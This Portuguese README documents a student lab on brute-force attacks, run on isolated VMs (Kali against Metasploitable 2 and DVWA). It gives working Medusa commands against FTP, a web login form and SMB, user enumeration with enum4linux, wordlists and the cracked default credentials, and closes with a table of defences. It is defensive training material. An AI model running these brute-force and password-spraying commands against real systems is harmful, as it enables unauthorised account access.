# Ataque de Força Bruta com Medusa (Kali Linux + Metasploitable 2 + DVWA)

Projeto feito para o desafio de código da DIO, sobre ataques de força bruta. A ideia foi montar um laboratório simples em casa, com duas máquinas virtuais isoladas, e testar na prática os ataques que a gente viu nas aulas: FTP, formulário web (DVWA) e SMB.

> ⚠️ Tudo aqui foi feito num laboratório isolado, com máquinas virtuais criadas só pra isso (Metasploitable 2 e DVWA, que são de propósito vulneráveis para estudo). Nunca rode essas técnicas contra sistemas que não sejam seus ou sem autorização.

## O laboratório

Usei o VirtualBox com duas VMs:

- **Kali Linux**: a máquina atacante, de onde rodei o Nmap e o Medusa;
- **Metasploitable 2**: o alvo, uma distribuição Linux cheia de falhas de propósito, usada só para estudo.

Em vez de rede Host-only (que não consegui configurar direito no meu VirtualBox), usei uma **rede interna** (Internal Network) com o nome `labattack`, configurada nas duas VMs, e defini os IPs manualmente:

- Kali: `192.168.100.20`
- Metasploitable 2: `192.168.100.10`

Testei a conexão com um ping simples antes de começar qualquer ataque:

![Ping entre as VMs](images/01-ping-ok.png)

## 1. Reconhecimento com Nmap

Antes de atacar qualquer coisa, rodei um scan pra ver quais serviços estavam abertos no alvo:

```bash
sudo nmap -sV -p 21,22,80,139,445 192.168.100.10
```

![Resultado do Nmap](images/02-nmap-scan.png)

Encontrei:
- **FTP** (porta 21, vsftpd 2.3.4, uma versão antiga e vulnerável, inclusive com backdoor conhecido)
- **SSH** (porta 22)
- **HTTP** (porta 80, onde o DVWA fica hospedado)
- **SMB** (portas 139 e 445, Samba)

Esses foram os três alvos dos ataques: FTP, o formulário de login do DVWA, e o SMB.

## 2. Força bruta no FTP

Criei duas listas simples de texto, uma de usuários e uma de senhas:

**usuarios_ftp.txt**
```
msfadmin
admin
ftp
root
```

**senhas_ftp.txt**
```
msfadmin
password
123456
admin
```

E rodei o Medusa com o módulo de FTP:

```bash
medusa -h 192.168.100.10 -U usuarios_ftp.txt -P senhas_ftp.txt -M ftp -t 4
```

Na primeira tentativa já encontrou a credencial:

![Medusa encontrando a senha do FTP](images/03-medusa-ftp.png)

```
ACCOUNT FOUND: [ftp] Host: 192.168.100.10 User: msfadmin Password: msfadmin [SUCCESS]
```

Para confirmar que o acesso realmente funciona, loguei manualmente:

```bash
ftp 192.168.100.10
```

![Login manual no FTP confirmando o acesso](images/04-ftp-login-manual.png)

Deu `230 Login successful`. A credencial `msfadmin/msfadmin` realmente dá acesso ao servidor.

## 3. Automatizando tentativas no formulário do DVWA

O DVWA tem um módulo próprio chamado "Brute Force", feito justamente pra treinar esse tipo de ataque. Antes de automatizar, entrei no DVWA (`admin`/`password`, que é o login padrão) e mudei o nível de segurança para **Low**, na seção "DVWA Security". Assim não entra em jogo nenhuma proteção extra (tipo token CSRF), o que deixa o cenário mais simples de entender:

![DVWA com segurança em Low](images/05-dvwa-security-low.png)

Esse formulário envia os dados via GET, então a URL fica assim quando você tenta logar:

```
http://192.168.100.10/dvwa/vulnerabilities/brute/?username=admin&password=senha&Login=Login
```

Como a página exige estar logado, também precisei pegar o cookie de sessão (`PHPSESSID`) do navegador, pelo F12 → Storage → Cookies, e passar ele junto no comando do Medusa, pra simular que o ataque está vindo de dentro da mesma sessão autenticada:

```bash
medusa -h 192.168.100.10 -u admin -P senhas_dvwa.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<seu_phpsessid>; security=low" \
  -t 4
```

Wordlist usada (`senhas_dvwa.txt`):
```
123456
letmein
admin
password
dvwa
```

Resultado:

![Medusa encontrando a senha do DVWA](images/06-medusa-dvwa.png)

```
ACCOUNT FOUND: [web-form] Host: 192.168.100.10 User: admin Password: password [SUCCESS]
```

## 4. Enumeração de usuários e password spraying em SMB

Diferente do FTP e do DVWA, aqui o objetivo não é testar muitas senhas pra um usuário só, e sim testar poucas senhas comuns contra vários usuários (o chamado **password spraying**), que é uma abordagem mais realista e evita bloqueio de conta por excesso de tentativas.

Primeiro precisei descobrir quais usuários existem no sistema. O SMB do Metasploitable 2 está mal configurado e permite listar contas sem autenticação nenhuma, usando o `enum4linux`:

```bash
enum4linux -U 192.168.100.10
```

![Lista de usuários enumerada via SMB](images/07-enum4linux-1.png)
![Continuação da lista de usuários](images/07-enum4linux-2.png)

Isso já é, por si só, uma falha de segurança importante: qualquer pessoa de fora consegue listar todas as contas do sistema sem nem precisar de login.

A partir dessa lista, separei alguns usuários reais para testar:

**usuarios_smb.txt**
```
msfadmin
root
postgres
service
user
backup
```

**senhas_comuns.txt**
```
123456
password
admin123
msfadmin
letmein1
```

E rodei o password spraying:

```bash
medusa -h 192.168.100.10 -U usuarios_smb.txt -P senhas_comuns.txt -M smbnt -t 4
```

![Medusa encontrando a senha via SMB](images/08-medusa-smb.png)

```
ACCOUNT FOUND: [smbnt] Host: 192.168.100.10 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

A mesma credencial do FTP (`msfadmin/msfadmin`) também dá acesso administrativo via SMB, o que mostra um problema clássico: reutilização de senha entre serviços diferentes.

## O que aprendi

Montar esse laboratório deixou bem claro por que senhas fracas e serviços antigos são um problema tão grande. Em nenhum dos três casos (FTP, DVWA, SMB) foi preciso de nada sofisticado, só listas de senha simples e um pouco de paciência. A parte mais interessante foi perceber que cada serviço pede uma abordagem diferente: no FTP é só usuário e senha, no DVWA tive que lidar com cookie de sessão e nível de segurança, e no SMB o primeiro passo nem foi "quebrar senha", foi descobrir que dava pra listar os usuários de graça.

## Como se proteger

| Onde | O que vi de errado | Como corrigir |
|---|---|---|
| FTP | Serviço antigo (vsftpd 2.3.4) e senha fraca/padrão | Trocar por SFTP, atualizar o serviço, não usar senhas óbvias |
| DVWA / formulário web | Sem limite de tentativas, sem captcha, sem autenticação em duas etapas | Bloquear a conta depois de X tentativas erradas, usar captcha, ativar MFA |
| SMB | Deixa listar usuários sem autenticação, senhas fracas | Restringir enumeração anônima, política de senha forte, bloqueio após tentativas falhas |
| Geral | Nada registrando essas tentativas | Monitorar e gerar alerta quando houver muitas tentativas de login falhas |

## Ferramentas usadas

- [Kali Linux](https://www.kali.org/)
- [Medusa](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap](https://nmap.org/book/)
- [DVWA](http://www.dvwa.co.uk/)
- enum4linux
